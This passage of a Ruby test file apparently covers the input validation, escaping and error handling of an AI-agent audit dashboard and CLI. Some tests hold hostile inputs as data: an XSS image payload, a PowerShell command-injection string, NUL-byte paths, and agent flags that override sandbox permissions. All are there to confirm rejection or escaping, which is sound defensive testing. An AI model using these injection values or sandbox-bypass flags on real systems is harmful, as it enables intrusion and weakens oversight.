    assert_equal 400, last_response.status
    assert_equal false, JSON.parse(last_response.body)["ok"]
  end

  def test_repo_inspect_rejects_invalid_utf8_path_without_500
    post "/api/repo-inspect", "path=%FF", { "CONTENT_TYPE" => "application/x-www-form-urlencoded" }

    assert_equal 400, last_response.status
    assert_equal false, JSON.parse(last_response.body)["ok"]
  end

  def test_job_toggle_and_delete_with_malformed_ids_render_404_not_500
    post "/jobs/invalid%00id/toggle"
    assert_equal 404, last_response.status
    post "/jobs/invalid%00id/delete"
    assert_equal 404, last_response.status
    post "/chains/invalid%00id/toggle"
    assert_equal 404, last_response.status
  end

  def test_logs_page_survives_non_scalar_duration_and_exit_code
    # /logs only reads the allowlisted ui-spawn log via SystemInspector.
    log_file = File.join(@config.logs_dir, "ui-spawn.log")
    FileUtils.mkdir_p(File.dirname(log_file))
    File.write(log_file, [
      JSON.generate("timestamp" => "2026-01-01T00:00:00Z", "status" => "ok",
                    "job_id" => "weird", "duration_sec" => { "nested" => 1 }, "exit_code" => true),
      JSON.generate("timestamp" => "2026-01-01T00:00:01Z", "status" => "failed",
                    "job_id" => "weird2", "duration_sec" => "12.5", "exit_code" => 127)
    ].join("\n"))

    get "/logs"

    assert_equal 200, last_response.status
    assert_includes last_response.body, "weird2"

    get "/logs?report_file=%00evil"
    assert_equal 200, last_response.status
  end

  def test_library_forms_render_agents_on_validation_error
    # A rejected create re-renders the form; the AI-draft card needs @agents
    # and would previously render with agents: nil.
    post "/prompts", { "title" => "", "content" => "" }
    assert_equal 422, last_response.status
    assert_includes last_response.body, "<option"
    assert_includes last_response.body, 'value="agy"'

    post "/scripts", { "name" => "broken-form", "content" => "#!/usr/bin/env bash\nif true; then\n" }
    assert_equal 422, last_response.status
    assert_includes last_response.body, "<option"
    assert_includes last_response.body, 'value="agy"'
  end

  # --- #189: report links ----------------------------------------------------

  def test_report_url_only_links_paths_that_reports_page_can_serve
    test_config = @config
    harness = Object.new
    harness.extend(AuditManager::Web::Helpers)
    harness.define_singleton_method(:app) { AuditManager::DashboardApp }
    harness.define_singleton_method(:config) { test_config }

    custom_dir = File.join(@tmp_dir, "custom-reports")
    FileUtils.mkdir_p(custom_dir)
    custom_report = File.join(custom_dir, "audit-custom.md")
    File.write(custom_report, "# Custom\n")

    # A file outside every allowed root must not produce a (always-403) link.
    assert_nil harness.report_url(custom_report)

    # A report inside reports_dir still links.
    inside = File.join(@config.reports_dir, "audit-inside.md")
    File.write(inside, "# Inside\n")
    assert_equal "/reports?file=#{URI.encode_www_form_component(inside)}", harness.report_url(inside)
    assert_nil harness.report_url(nil)
    assert_nil harness.report_url("")
  end

  def test_drafting_pipeline_request_json_honors_config_default_bin_override
    drafter = AuditManager::AgentDrafter.new(config: @config)
    seen = []
    resolver = lambda do |bin|
      seen << bin
      "/resolved/agent"
    end

    @config.stub(:default_agent_bin_for, "/opt/custom-agent") do
      AuditManager::AgentRegistry.stub(:resolve_binary, resolver) do
        drafter.stub(:execute_readonly, ["{\"ok\":true}", "", 0, false]) do
          result = drafter.request_json(prompt: "draft", agent_type: "agy")
          assert_equal true, result[:ok]
        end
      end
    end

    assert_includes seen, "/opt/custom-agent"
  end

  def test_drafting_pipeline_request_json_returns_error_hash_when_execution_raises
    drafter = AuditManager::AgentDrafter.new(config: @config)
    raising = ->(**) { raise Errno::ENOENT, "agy" }

    AuditManager::AgentRegistry.stub(:resolve_binary, "/fake/agy") do
      drafter.stub(:execute_readonly, raising) do
        result = drafter.request_json(prompt: "draft", agent_type: "agy")
        assert_equal false, result[:ok]
        assert_includes result[:error], "could not be executed"
        refute_kind_of Exception, result
      end
    end
  end

  def test_drafting_pipeline_powershell_script_prompt_example_is_parseable_json
    drafter = AuditManager::ResourceDrafter.new(config: @config)

    @config.stub(:default_script_ext, ".ps1") do
      prompt = drafter.send(:build_script_prompt, "list large files")
      json_block = prompt[/```json klim-script-draft\s*\n(.*?)```/m, 1]
      refute_nil json_block
      parsed = JSON.parse(json_block)
      assert parsed.key?("content")
      assert_equal "$ErrorActionPreference = \"Stop\"\n...", parsed["content"]
    end
  end

  def test_drafting_pipeline_dry_run_script_uses_configured_powershell_extension
    drafter = AuditManager::ResourceDrafter.new(config: @config)
    seen_ext = nil
    syntax = lambda do |_content, ext: nil|
      seen_ext = ext
      { ok: true, error: nil }
    end

    @config.stub(:default_script_ext, ".ps1") do
      drafter.instance_variable_get(:@script_store).stub(:check_syntax, syntax) do
        result = drafter.send(:dry_run_script, "list large files", "agy")
        assert_includes result.dig("draft", "content"), "$ErrorActionPreference"
        assert_equal ".ps1", seen_ext
      end
    end
  end

  def test_drafting_pipeline_dry_run_powershell_script_escapes_intent_metacharacters
    drafter = AuditManager::ResourceDrafter.new(config: @config)
    syntax = ->(_content, **_opts) { { ok: true, error: nil } }
    intent = "audit $(calc) \"quote\" $env:X `tick` it's\nWrite-Output pwned"

    # Uppercase ".PS1" also covers case-insensitive ext matching.
    @config.stub(:default_script_ext, ".PS1") do
      drafter.instance_variable_get(:@script_store).stub(:check_syntax, syntax) do
        result = drafter.send(:dry_run_script, intent, "agy")
        script = result.dig("draft", "content")
        refute_nil script

        # Intent is assigned via a true single-quoted literal variable on its
        # own line: CR/LF collapsed to a space, ' doubled, $(...)/$var/
        # backtick/" stay literal inside the quotes and cannot execute.
        expected_assignment = "$Intent = 'audit $(calc) \"quote\" $env:X `tick` it''s Write-Output pwned'"
        assert_includes script, expected_assignment

        # The Write-Output line interpolates only the variable, never raw intent.
        intent_line = script.lines.grep(/Write-Output "- Intent:/).first
        refute_nil intent_line
        assert_equal 'Write-Output "- Intent: $Intent"', intent_line.strip
        refute_includes intent_line, "calc"
        refute_includes intent_line, "$env"

        # No executable breakout: the embedded newline was collapsed, so
        # "Write-Output pwned" never appears as its own line, and the only
        # line containing $(calc) is the single-quoted $Intent assignment.
        refute(script.lines.any? { |line| line.strip == "Write-Output pwned" })
        calc_lines = script.lines.select { |line| line.include?("$(calc)") }
        assert_equal 1, calc_lines.size
        assert calc_lines.first.start_with?("$Intent = '"), "expected $(calc) only inside single-quoted $Intent assignment: #{calc_lines.first.inspect}"
      end
    end
  end

  def test_drafting_pipeline_powershell_prompt_treats_uppercase_ps1_ext_as_powershell
    drafter = AuditManager::ResourceDrafter.new(config: @config)

    @config.stub(:default_script_ext, ".PS1") do
      prompt = drafter.send(:build_script_prompt, "list large files")
      assert_includes prompt, "PowerShell"
      json_block = prompt[/```json klim-script-draft\s*\n(.*?)```/m, 1]
      parsed = JSON.parse(json_block)
      assert_equal "$ErrorActionPreference = \"Stop\"\n...", parsed["content"]
    end
  end

  def test_drafting_pipeline_dry_run_bash_script_passes_sh_ext_to_check_syntax
    drafter = AuditManager::ResourceDrafter.new(config: @config)
    seen_ext = nil
    syntax = lambda do |_content, ext: nil|
      seen_ext = ext
      { ok: true, error: nil }
    end

    @config.stub(:default_script_ext, ".sh") do
      drafter.instance_variable_get(:@script_store).stub(:check_syntax, syntax) do
        result = drafter.send(:dry_run_script, "list large files", "agy")
        assert result.dig("draft", "content").start_with?("#!/usr/bin/env bash")
        assert_equal ".sh", seen_ext
      end
    end
  end

  def test_drafting_pipeline_normalize_script_draft_passes_configured_ext_to_check_syntax
    drafter = AuditManager::ResourceDrafter.new(config: @config)
    seen_ext = nil
    syntax = lambda do |_content, ext: nil|
      seen_ext = ext
      { ok: true, error: nil }
    end

    @config.stub(:default_script_ext, ".sh") do
      drafter.instance_variable_get(:@script_store).stub(:check_syntax, syntax) do
        result = drafter.send(:normalize_script_draft, { "name" => "wrapper", "content" => "#!/usr/bin/env bash\n" }, "agy")
        assert_equal true, result["ok"]
        assert_equal ".sh", seen_ext
      end
    end
  end

  def test_drafting_pipeline_request_json_resolves_fake_executable_from_path_and_pathext
    fake_bin = File.join(@tmp_dir, "draft-fake-bin")
    FileUtils.mkdir_p(fake_bin)
    # No shebang / invalid command: resolution succeeds via PATH (and PATHEXT
    # on Windows), then spawning the fake executable fails cleanly.
    fake_name = "klim-fake-drafter"
    fake_path = if AuditManager::Platform.windows?
                  File.join(fake_bin, "#{fake_name}.CMD")
                else
                  File.join(fake_bin, fake_name)
                end
    File.write(fake_path, AuditManager::Platform.windows? ? "@echo off\r\nnot-a-real-command\r\n" : "not an executable format\n")
    File.chmod(0o755, fake_path) unless AuditManager::Platform.windows?

    prev_path = ENV["PATH"]
    prev_agent_bin = ENV["AUDIT_DEFAULT_AGENT_BIN"]
    begin
      ENV["PATH"] = "#{fake_bin}#{File::PATH_SEPARATOR}#{prev_path}"
      ENV["AUDIT_DEFAULT_AGENT_BIN"] = fake_name

      drafter = AuditManager::AgentDrafter.new(config: @config)
      _out, _warn = capture_io do
        assert_equal fake_name, @config.default_agent_bin_for("agy")
        assert_equal File.expand_path(fake_path), AuditManager::AgentRegistry.resolve_binary(fake_name)
        result = drafter.request_json(prompt: "draft", agent_type: "agy")
        refute result[:ok]
        assert_includes result[:error], "Agent 'agy'"
        refute_kind_of Exception, result
      end
    ensure
      prev_path.nil? ? ENV.delete("PATH") : ENV["PATH"] = prev_path
      prev_agent_bin.nil? ? ENV.delete("AUDIT_DEFAULT_AGENT_BIN") : ENV["AUDIT_DEFAULT_AGENT_BIN"] = prev_agent_bin
    end
  end

  def test_drafting_pipeline_dry_run_script_uses_real_binary_resolution_and_syntax_check
    fake_bin = File.join(@tmp_dir, "draft-syntax-bin")
    FileUtils.mkdir_p(fake_bin)
    windows = AuditManager::Platform.windows?
    if windows
      File.write(File.join(fake_bin, "pwsh.CMD"), "@echo off\r\nexit /b 0\r\n")
    else
      fake_bash = File.join(fake_bin, "bash")
      # Use /bin/sh: an env bash shebang would re-resolve bash through the overridden PATH and recurse.
      File.write(fake_bash, "#!/bin/sh\nexit 0\n")
      File.chmod(0o755, fake_bash)
    end

    prev_path = ENV["PATH"]
    begin
      ENV["PATH"] = "#{fake_bin}#{File::PATH_SEPARATOR}#{prev_path}"
      drafter = AuditManager::ResourceDrafter.new(config: @config)
      @config.stub(:default_script_ext, windows ? ".ps1" : ".sh") do
        result = drafter.send(:dry_run_script, "list large files", "agy")
        assert result["ok"]
        assert_equal true, result["syntax"][:ok]
        refute result["syntax"][:skipped]
        assert_includes result.dig("draft", "content"), windows ? "$ErrorActionPreference" : "#!/usr/bin/env bash"
      end
    ensure
      prev_path.nil? ? ENV.delete("PATH") : ENV["PATH"] = prev_path
    end
  end

  def test_generated_powershell_templates_and_drafts_parse_with_pwsh
    shell = AuditManager::AgentRegistry.resolve_binary("pwsh") || AuditManager::AgentRegistry.resolve_binary("powershell")
    skip "pwsh is required to parse generated PowerShell templates" unless shell

    store = AuditManager::ScriptStore.new(@config)
    store.templates(windows: true).each_value do |content|
      assert_powershell_syntax(content, shell: shell)
    end
    assert_powershell_syntax(@config.default_inline_script(windows: true), shell: shell)

    drafter = AuditManager::ResourceDrafter.new(config: @config)
    @config.stub(:default_script_ext, ".ps1") do
      draft = drafter.send(:dry_run_script, 'audit $(calc) "quote" $env:X `tick`', "agy")
      assert_powershell_syntax(draft.dig("draft", "content"), shell: shell)
    end
  end

  def test_drafting_pipeline_timeout_sec_value_handles_non_finite_and_non_scalar
    value = ->(raw) { AuditManager::AgentDrafter.timeout_sec_value(raw) }

    assert_equal 0, value.call(Float::INFINITY)
    assert_equal 0, value.call(-Float::INFINITY)
    assert_equal 0, value.call(Float::NAN)
    assert_equal 0, value.call(nil)
    assert_equal 0, value.call(true)
    assert_equal 0, value.call(false)
    assert_equal 0, value.call([])
    assert_equal 0, value.call({})
    assert_equal 0, value.call("abc")
    assert_equal(-5, value.call(-5))
    assert_equal 0, value.call(0)
    assert_equal 12, value.call(12.9)
    assert_equal 300, value.call("300")
    # String branch: "1e999".to_i is 1 (unlike Float 1e999 -> Infinity).
    assert_equal 1, value.call("1e999")
  end

  def test_drafting_pipeline_resource_job_draft_ignores_non_scalar_and_non_finite_timeout_sec
    drafter = AuditManager::ResourceDrafter.new(config: @config)
    default = AuditManager::Config::DEFAULT_TIMEOUT_SEC

    [
      { "id" => "array-timeout", "timeout_sec" => [5] },
      { "id" => "hash-timeout", "timeout_sec" => { "nested" => true } },
      { "id" => "bool-timeout", "timeout_sec" => true },
      { "id" => "infinity-timeout", "timeout_sec" => Float::INFINITY },
      { "id" => "nan-timeout", "timeout_sec" => Float::NAN }
    ].each do |parsed|
      result = drafter.send(:normalize_job_draft, parsed, "agy", @repo_dir)
      assert_equal default, result.dig("draft", "timeout_sec"), "expected default timeout for #{parsed["id"]}"
    end
  end

  def test_drafting_pipeline_request_json_sanitizes_argument_error_with_control_bytes
    drafter = AuditManager::AgentDrafter.new(config: @config)
    # ArgumentError is what a NUL-byte prompt raises from Open3 spawn
    # ("string contains null byte"); its message must be sanitized.
    raising = ->(**) { raise ArgumentError, "bad\x00prompt\r\n\e[31mRED\e[0m" }

    AuditManager::AgentRegistry.stub(:resolve_binary, "/fake/agy") do
      drafter.stub(:execute_readonly, raising) do
        result = drafter.request_json(prompt: "bad\x00prompt", agent_type: "agy")
        assert_equal false, result[:ok]
        assert_includes result[:error], "could not be executed"
        assert_predicate result[:error], :valid_encoding?
        refute_includes result[:error], "\x00"
        refute_includes result[:error], "\e"
        refute_includes result[:error], "\r"
        refute_includes result[:error], "\n"
      end
    end
  end

  def test_drafting_pipeline_chain_draft_ignores_non_scalar_timeout_sec
    chain_drafter = AuditManager::ChainDrafter.new(config: @config)
    jobs = [{ "id" => "existing-step", "repo_dir" => @repo_dir }]
    parsed = {
      "suggested_new_jobs" => [
        { "id" => "hash-timeout", "audit_prompt" => "do work", "timeout_sec" => { "nested" => true } },
        { "id" => "array-timeout", "audit_prompt" => "do work", "timeout_sec" => [5] }
      ],
      "steps" => ["existing-step"],
      "cron_expr" => "",
      "handoff_mode" => "best_effort"
    }

    result = chain_drafter.send(:normalize_response, parsed, "agy", jobs)
    timeouts = result["suggested_new_jobs"].map { |job| job["timeout_sec"] }
    assert_equal [AuditManager::Config::DEFAULT_TIMEOUT_SEC] * 2, timeouts
  end

  def test_drafting_pipeline_chain_dry_run_suggested_job_includes_workspace_mode
    chain_drafter = AuditManager::ChainDrafter.new(config: @config)
    result = chain_drafter.send(:build_dry_run_response, "second opinion review", "agy", [])
    suggested = result["suggested_new_jobs"].first
    refute_nil suggested
    assert_equal AuditManager::Config::DEFAULT_WORKSPACE_MODE, suggested["workspace_mode"]
    assert_equal @config.default_agent_bin_for("opencode"), suggested["agent_bin"]
  end

  def test_dashboard_poll_state_is_unconditional_and_job_form_has_no_report_dir_input
    get "/"
    assert_equal 200, last_response.status
    assert_match(/<div id="dashboard-poll-state"[^>]*data-total-runs="0"[^>]*data-running-ids=""[^>]*data-last-run-at=""/, last_response.body)

    create_sample_job
    lock_path = File.join(@config.locks_dir, "sample-local-audit.lock")
    File.open(lock_path, File::RDWR | File::CREAT, 0o644) do |f|
      assert f.flock(File::LOCK_EX | File::LOCK_NB)
      get "/"
      assert_match(/data-running-ids="sample-local-audit"/, last_response.body)
      assert_includes last_response.body, "live-poll-banner"
      f.flock(File::LOCK_UN)
    end

    # report_dir is server-controlled; the form must not offer a misleading
    # editable field whose value is discarded on submit.
    get "/jobs/new"
    assert_equal 200, last_response.status
    refute_match(/name="report_dir"/, last_response.body)
  end

  def test_script_views_match_jobs_through_symlinked_data_dir
    real_data = File.join(@tmp_dir, "real-data")
    linked_data = File.join(@tmp_dir, "linked-data")
    FileUtils.mkdir_p(File.join(real_data, "scripts"))
    begin
      File.symlink(real_data, linked_data)
    rescue NotImplementedError, Errno::EPERM, Errno::EACCES
      skip "symlinks are not permitted on this platform"
    end

    ENV["KLIM_DATA_DIR"] = linked_data
    ENV["AUDIT_DATA_DIR"] = linked_data
    config = AuditManager::Config.new(data_dir: linked_data)
    config.bootstrap!
    real_script = File.join(real_data, "scripts", "view-match.sh")
    File.write(real_script, "#!/usr/bin/env bash\necho ok\n")
    File.chmod(0o755, real_script)

    job_attrs = {
      "id" => "uses-view-match",
      "name" => "Uses View Match",
      "repo_dir" => @repo_dir,
      "source_type" => "file",
      "script_path" => File.join(linked_data, "scripts", "view-match.sh"),
      "timeout_sec" => 60
    }
    AuditManager::JobStore.new(config).save(job_attrs, creating: true)

    get "/scripts"
    assert_equal 200, last_response.status
    assert_includes last_response.body, "uses-view-match", "scripts page must resolve symlinked script paths"

    get "/jobs/uses-view-match/edit"
    assert_equal 200, last_response.status
    assert_match(/<option value="[^"]*" data-script-name="view-match" selected>/, last_response.body)
  end

  def test_chain_run_view_escapes_manifest_step_index
    create_sample_job
    chain_store = AuditManager::ChainStore.new(@config)
    chain_store.save({
                       "id" => "escape-chain",
                       "name" => "Escape Chain",
                       "steps" => ["sample-local-audit"],
                       "enabled" => true
                     }, creating: true)
    manifest_dir = File.join(@config.chains_dir, "escape-chain", "runs", "run-1")
    FileUtils.mkdir_p(manifest_dir)
    manifest = {
      "chain_run_id" => "run-1",
      "chain_id" => "escape-chain",
      "status" => "ok",
      "started_at" => "2026-01-01T00:00:00Z",
      "duration_sec" => 1.0,
      "steps" => [{
        "step_index" => "<img src=x onerror=alert(1)>",
        "job_id" => "sample-local-audit",
        "status" => "ok",
        "duration_sec" => 1.0
      }]
    }
    File.write(File.join(manifest_dir, "manifest.json"), JSON.generate(manifest))

    get "/chains/escape-chain/runs", { "run_id" => "run-1" }
    assert_equal 200, last_response.status
    assert_includes last_response.body, "&lt;img src=x onerror=alert(1)&gt;"
    refute_includes last_response.body, "<img src=x onerror=alert(1)>"
  end

  # --- #187 & #202: web routes boundary --------------------------------------

  def test_api_jobs_preserves_inline_file_and_context_report_fields
    store = AuditManager::JobStore.new(@config)
    evil_reports = File.join(@tmp_dir, "evil-reports")
    inline_script = "#!/usr/bin/env bash\necho 'API inline report'\n"

    post "/api/jobs", JSON.generate({ "id" => "api-inline", "name" => "API Inline",
                                      "repo_dir" => @repo_dir, "source_type" => "inline",
                                      "inline_script" => inline_script, "report_dir" => evil_reports }),
         "CONTENT_TYPE" => "application/json"
    assert_equal 201, last_response.status, last_response.body
    inline = JSON.parse(last_response.body)["created"].first
    assert_equal "inline", inline["source_type"]
    assert_equal store.script_path_for("api-inline"), inline["script_path"]
    assert_includes File.read(inline["script_path"]), "API inline report"
    assert_equal @config.reports_dir, store.find("api-inline")["report_dir"]

    script_file = File.join(@tmp_dir, "library-audit.sh")
    File.write(script_file, "#!/usr/bin/env bash\necho 'library'\n")
    post "/api/jobs", JSON.generate({ "id" => "api-file", "name" => "API File",
                                      "repo_dir" => @repo_dir, "source_type" => "file",
                                      "script_path" => script_file, "report_dir" => evil_reports }),
         "CONTENT_TYPE" => "application/json"
    assert_equal 201, last_response.status, last_response.body
    assert_equal File.expand_path(script_file), store.find("api-file")["script_path"]
    assert_equal @config.reports_dir, store.find("api-file")["report_dir"]

    context_report = "audit-context.md"
    File.write(File.join(@config.reports_dir, context_report), "# Context\n")
    post "/api/jobs", JSON.generate({ "id" => "api-context", "name" => "API Context",
                                      "repo_dir" => @repo_dir, "source_type" => "prompt",
                                      "audit_prompt" => "do work", "context_report_path" => context_report,
                                      "report_dir" => evil_reports }),
         "CONTENT_TYPE" => "application/json"
    assert_equal 201, last_response.status, last_response.body
    assert_equal context_report, store.find("api-context")["context_report_path"]
    assert_equal @config.reports_dir, store.find("api-context")["report_dir"]

    # Validation still applies to the fields newly preserved by the whitelist.
    invalid_jobs = [
      { "id" => "api-inline-empty", "name" => "Empty Inline", "repo_dir" => @repo_dir,
        "source_type" => "inline", "inline_script" => "  " },
      { "id" => "api-file-empty", "name" => "Empty File", "repo_dir" => @repo_dir,
        "source_type" => "file" },
      { "id" => "api-bad-context", "name" => "Bad Context", "repo_dir" => @repo_dir,
        "source_type" => "prompt", "audit_prompt" => "do work", "context_report_path" => "not-a-report.txt" }
    ]
    post "/api/jobs", JSON.generate({ "jobs" => invalid_jobs }), "CONTENT_TYPE" => "application/json"
    assert_equal 422, last_response.status
    errors = JSON.parse(last_response.body)["errors"]
    assert_equal 3, errors.size
    assert_includes errors[0], "script content is empty"
    assert_includes errors[1], "script_path is empty"
    assert_includes errors[2], "context_report_path must be a .md file"
  end

  def test_job_forms_reject_forbidden_agent_args_on_create_and_update
    base = {
      "id" => "form-args-job", "name" => "Form Args Job", "enabled" => "true",
      "repo_dir" => @repo_dir, "source_type" => "prompt", "audit_prompt" => "do work",
      "agent_type" => "agy", "agent_args" => "--model gpt-5"
    }
    store = AuditManager::JobStore.new(@config)

    post "/jobs", base.merge("agent_args" => "--dangerously-skip-permissions -C /tmp/evil")
    assert_equal 422, last_response.status
    assert_includes last_response.body, "sandbox/approval override flag"
    assert_nil store.find("form-args-job")

    post "/jobs", base.merge("agent_args" => "-C /tmp/evil")
    assert_equal 422, last_response.status
    assert_includes last_response.body, "directory override flag"
    assert_nil store.find("form-args-job")

    post "/jobs", base
    assert_equal 302, last_response.status
    assert_equal "--model gpt-5", store.find("form-args-job")["agent_args"]

    post "/jobs/form-args-job", base.merge("agent_args" => "--dangerously-skip-permissions -C /tmp/evil")
    assert_equal 422, last_response.status
    assert_includes last_response.body, "sandbox/approval override flag"
    assert_equal "--model gpt-5", store.find("form-args-job")["agent_args"]

    post "/jobs/form-args-job", base.merge("agent_args" => "--model claude-sonnet")
    assert_equal 302, last_response.status
    assert_equal "--model claude-sonnet", store.find("form-args-job")["agent_args"]
  end

  def test_json_body_invalid_utf8_returns_400_across_routes
    bodies = [
      "{\"intent\":\"\xFF\"}".b,
      "{\"agent_type\":\"agy\",\"agent_args\":\"--model \xFF\"}".b,
      "{\"id\":\"\xFF\",\"name\":\"x\"}".b
    ]
    routes = ["/api/jobs", "/api/chains/draft", "/api/jobs/draft", "/api/prompts/draft", "/api/scripts/draft"]

    routes.each do |route|
      bodies.each do |body|
        post route, body, { "CONTENT_TYPE" => "application/json" }
        assert_equal 400, last_response.status, "#{route} body=#{body.inspect}"
        assert_equal false, JSON.parse(last_response.body)["ok"]
      end
    end

    # Valid multibyte UTF-8 still parses correctly at the boundary.
    post "/api/jobs", JSON.generate({ "id" => "utf8-api", "name" => "Café ✓",
                                      "repo_dir" => @repo_dir, "source_type" => "prompt",
                                      "audit_prompt" => "café" }), "CONTENT_TYPE" => "application/json"
    assert_equal 201, last_response.status, last_response.body
    assert_equal "Café ✓", AuditManager::JobStore.new(@config).find("utf8-api")["name"]
  end

  def test_chains_runs_rejects_invalid_encoding_run_id_without_500
    create_sample_job("runs-boundary-job")
    chain_store = AuditManager::ChainStore.new(@config)
    chain_store.save({ "id" => "runs-boundary-chain", "name" => "Runs Boundary", "steps" => ["runs-boundary-job"] }, creating: true)

    assert_nil chain_store.read_run("runs-boundary-chain", "\xFFbad".dup.force_encoding("UTF-8"))

    ["%FF", "run-%FF"].each do |encoded|
      get "/chains/runs-boundary-chain/runs?run_id=#{encoded}"
      assert_includes 400..499, last_response.status, "run_id=#{encoded}"
      refute_equal 500, last_response.status
    end

    get "/?lang=%FF"
    assert_equal 400, last_response.status
  end

  def test_read_text_file_rejects_non_utf8_with_empathetic_validation_error
    cli = AuditManager::CLI.new([], config: @config)
    binary_path = File.join(@tmp_dir, "binary.txt")
    File.binwrite(binary_path, "bad\xff\xfe".b)

    error = assert_raises(AuditManager::ValidationError) do
      cli.send(:read_text_file!, binary_path, "prompt body")
    end
    assert_includes error.message, "prompt body"
    assert_includes error.message, "UTF-8"
    assert_includes error.message, "To fix"

    valid_path = File.join(@tmp_dir, "valid.txt")
    File.binwrite(valid_path, "hello\r\nworld\n".b)
    assert_equal "hello\nworld\n", cli.send(:read_text_file!, valid_path, "prompt body")
  end

  def test_cli_prompt_and_inline_job_creation_reject_non_utf8_files_without_backtrace
    binary_path = File.join(@tmp_dir, "binary.txt")
    File.binwrite(binary_path, "bad\xff\xfe".b)

    [
      ["prompts", "create", "--id", "bin-prompt", "--title", "Binary", "--file", binary_path],
      ["jobs", "create", "--id", "bin-job", "--name", "Binary", "--repo", @repo_dir,
       "--source", "inline", "--inline-file", binary_path]
    ].each do |argv|
      code, _out, err = run_cli(argv)
      assert_equal 2, code, err
      assert_equal 1, err.lines.count, err
      assert_includes err, "Error:"
      assert_includes err, "UTF-8"
      assert_includes err, "To fix"
      refute_match(/:\d+:in /, err)
    end
  end

  def test_exe_klim_rejects_non_utf8_file_with_one_sanitized_line_and_exit_two
    binary_path = File.join(@tmp_dir, "binary.txt")
    File.binwrite(binary_path, "bad\xff\xfe".b)
    env = ISOLATED_ENV_KEYS.to_h { |key| [key, nil] }
    env["KLIM_DATA_DIR"] = @data_dir
    env["AUDIT_DATA_DIR"] = @data_dir
    env["KLIM_NO_UPDATE_CHECK"] = "1"

    exe = File.expand_path("../exe/klim", __dir__)
    _out, err, status = Open3.capture3(env, RbConfig.ruby, exe,
                                       "prompts", "create", "--id", "bin-prompt",
                                       "--title", "Binary", "--file", binary_path,
                                       chdir: @tmp_dir)

    assert_equal 2, status.exitstatus, err
    assert_equal 1, err.lines.count, err
    assert_includes err, "UTF-8"
    refute_match(/:\d+:in /, err)
  end

  def test_cli_main_sanitizes_unresolved_home_argument_error_without_backtrace
    err = StringIO.new
    original_stderr = $stderr
    $stderr = err
    raising_data_dir = ->(*, **) { raise ArgumentError, "Cannot resolve a user home directory. To fix, set HOME." }
    code = AuditManager::Platform.stub(:default_data_dir, raising_data_dir) do
      AuditManager::CLI.main(["status"])
    end

    assert_equal 2, code
    assert_equal 1, err.string.lines.count, err.string
    assert_includes err.string, "Error:"
    assert_includes err.string, "home directory"
    refute_match(/:\d+:in /, err.string)
  ensure
    $stderr = original_stderr
  end

  def test_cli_run_sanitizes_encoding_and_argument_errors_to_one_line
    [Encoding::CompatibilityError, ArgumentError].each do |error_class|
      broken_store = Object.new
      broken_store.define_singleton_method(:all) { raise error_class, "bad\xff\xfe byte\r\n" }

      AuditManager::JobStore.stub(:new, broken_store) do
        code, _out, err = run_cli(["status"])
        assert_equal 2, code, err
        assert_equal 1, err.lines.count, err
        assert_includes err, "Error:"
        assert_predicate err, :valid_encoding?
        refute_match(/:\d+:in /, err)
      end
    end
  end

  def test_chain_handoff_linear_scan_on_large_backtick_runs_and_extraction_semantics
    adversarial = ("```" * 20_000) + "\n"
    started = Process.clock_gettime(Process::CLOCK_MONOTONIC)
    assert_nil AuditManager::ChainHandoff.extract_last_fenced_json(adversarial, required_tag: "klim-handoff")
    elapsed = Process.clock_gettime(Process::CLOCK_MONOTONIC) - started
    assert_operator elapsed, :<, 2.0, "expected a linear scan, took #{elapsed.round(3)}s"

    valid = <<~MD
      inline ``` not a fence
      # Report
      ```json klim-handoff
      {"continue": true, "summary": "first"}
      ```
      ```
      ```json klim-handoff
      {"continue": false, "summary": "last"}
      ```
    MD
    result = AuditManager::ChainHandoff.extract("#{adversarial}#{valid}")
    assert result[:found]
    assert result[:valid], result[:error]
    assert_equal "last", result[:data]["summary"]
    assert_equal false, result[:data]["continue"]

    indented = "  ```json klim-handoff\r\n{\"summary\": \"indented\"}\r\n  ```\r\n"
    indented_result = AuditManager::ChainHandoff.extract(indented)
    assert indented_result[:valid], indented_result[:error]
    assert_equal "indented", indented_result[:data]["summary"]
  end

  def test_multi_repo_chain_does_not_leak_worktree_branch
    repo_b = File.join(@tmp_dir, "other_repo")
    FileUtils.mkdir_p(repo_b)
    init_temp_git_repo(repo_b)
    job_store = AuditManager::JobStore.new(@config)
    chain_store = AuditManager::ChainStore.new(@config)
    [["cross-repo-a", @repo_dir], ["cross-repo-b", repo_b]].each do |id, repo|
      job_store.save(
        { "id" => id, "name" => id, "repo_dir" => repo, "source_type" => "prompt",
          "audit_prompt" => "audit", "timeout_sec" => 30 },
        creating: true
      )
    end
    chain_store.save(
      { "id" => "cross-repo-chain", "name" => "Cross Repo", "steps" => %w[cross-repo-a cross-repo-b],
        "handoff_mode" => "best_effort", "stop_on_error" => true },
      creating: true
    )

    branch_a = "klim/cross-repo-a/20261223-120000-abcd"
    contexts = []
    fake_run = lambda do |job_id, options = {}|
      chain_context = options[:chain_context]
      contexts << [job_id, chain_context]
      {
        "run_id" => "run-#{job_id}", "status" => "ok", "duration_sec" => 0.0,
        "exit_code" => 0, "report_file" => nil,
        "repo_dir" => job_id == "cross-repo-a" ? @repo_dir : repo_b,
        "worktree_branch" => job_id == "cross-repo-a" ? branch_a : nil
      }
    end

    chain_runner = AuditManager::ChainRunner.new(config: @config)
    inner_runner = chain_runner.instance_variable_get(:@runner)
    manifest = inner_runner.stub(:run_job, fake_run) do
      chain_runner.run_chain("cross-repo-chain")
    end
    assert_equal "ok", manifest["status"]
    step2 = manifest["steps"][1]
    input_payload = JSON.parse(File.read(step2["input_file"]))
    assert_nil input_payload["prev_worktree_branch"]
    assert_equal "cross-repo-a", input_payload["prev_job_id"]

    _job_id, ctx = contexts.last
    assert_nil ctx[:prev_worktree_branch]
    assert_nil ctx[:prev_repo_dir]
    refute_includes ctx[:prompt_suffix], "Previous Worktree Branch"
    refute_includes ctx[:prompt_suffix], branch_a
  end

  def test_chain_runner_resolve_prev_worktree_guards_cross_repo_branch
    repo_b = File.join(@tmp_dir, "other_repo")
    FileUtils.mkdir_p(repo_b)
    init_temp_git_repo(repo_b)
    chain_runner = AuditManager::ChainRunner.new(config: @config)
    branch = "klim/step-a/20261223-120000-abcd"
    prev_step = { "repo_dir" => @repo_dir, "worktree_branch" => branch }

    same_branch, same_repo = chain_runner.send(:resolve_prev_worktree, { "repo_dir" => @repo_dir }, prev_step, {})
    assert_equal branch, same_branch
    assert_equal @repo_dir, same_repo

    no_repo_branch, no_repo = chain_runner.send(:resolve_prev_worktree, { "repo_dir" => nil }, prev_step, {})
    assert_equal branch, no_repo_branch
    assert_equal @repo_dir, no_repo

